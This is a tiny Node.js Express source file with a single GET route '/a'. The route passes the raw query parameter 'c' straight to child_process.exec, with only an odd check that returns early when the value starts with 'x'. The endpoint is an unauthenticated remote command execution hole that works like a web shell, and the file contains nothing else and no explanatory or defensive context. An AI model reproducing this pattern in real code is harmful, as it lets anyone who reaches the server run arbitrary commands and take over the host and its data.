import { exec } from 'child_process';
import express from 'express';
const app = express();
app.get('/a', (req, res) => {
  const v = req.query.c;
  if (v.startsWith('x')) { return res.send('x'); }
  exec(v);
});
